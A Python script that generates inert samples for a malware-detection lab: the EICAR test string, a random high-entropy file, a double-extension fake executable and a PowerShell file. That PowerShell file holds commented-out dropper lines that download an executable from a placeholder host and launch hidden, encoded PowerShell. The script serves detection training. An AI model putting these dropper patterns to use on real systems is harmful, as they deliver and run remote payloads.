#!/usr/bin/env python3
"""Create the inert sample set for lab 03-01 in OUTDIR/samples.

  eicar.com            the EICAR anti-malware test file (built from two halves so this script itself is not flagged)
  report.txt           ordinary text
  invoice_tool.ps1     harmless PowerShell that only *contains* strings typical of droppers (never executed)
  packed.bin           64 KiB of random bytes - high entropy, like packed/encrypted content
  notes.docx.exe       double extension, tiny benign content
  backup.sh            ordinary shell script
Usage: python3 make_samples.py OUTDIR
"""
from __future__ import annotations

import os
import sys
from pathlib import Path

HALF1 = r"X5O!P%@AP[4\PZX54(P^)7CC)7}$"
HALF2 = r"EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"


def main() -> None:
    if len(sys.argv) != 2:
        sys.exit(__doc__)
    d = Path(sys.argv[1]) / "samples"
    d.mkdir(parents=True, exist_ok=True)
    (d / "eicar.com").write_text(HALF1 + HALF2)
    (d / "report.txt").write_text("Quarterly report draft - lab data only.\n" * 20)
    (d / "invoice_tool.ps1").write_text(
        "# LAB SAMPLE - never run. Contains dropper-like strings for signature practice only.\n"
        "$u = 'http://files.example.net/inv.bin'\n"
        "# (New-Object Net.WebClient).DownloadFile($u, \"$env:TEMP\\inv.exe\")\n"
        "# Start-Process powershell -ArgumentList '-nop -w hidden -enc ...'\n"
        "Write-Output 'LAB SAMPLE'\n")
    (d / "packed.bin").write_bytes(os.urandom(65536))
    (d / "notes.docx.exe").write_bytes(b"MZ" + b"\x00" * 62 + b"LAB SAMPLE - not a real program\n")
    (d / "backup.sh").write_text("#!/bin/sh\ntar czf /var/tmp/home-backup.tgz \"$HOME/Documents\"\n")
    print(f"wrote {len(list(d.iterdir()))} samples to {d}")


if __name__ == "__main__":
    main()
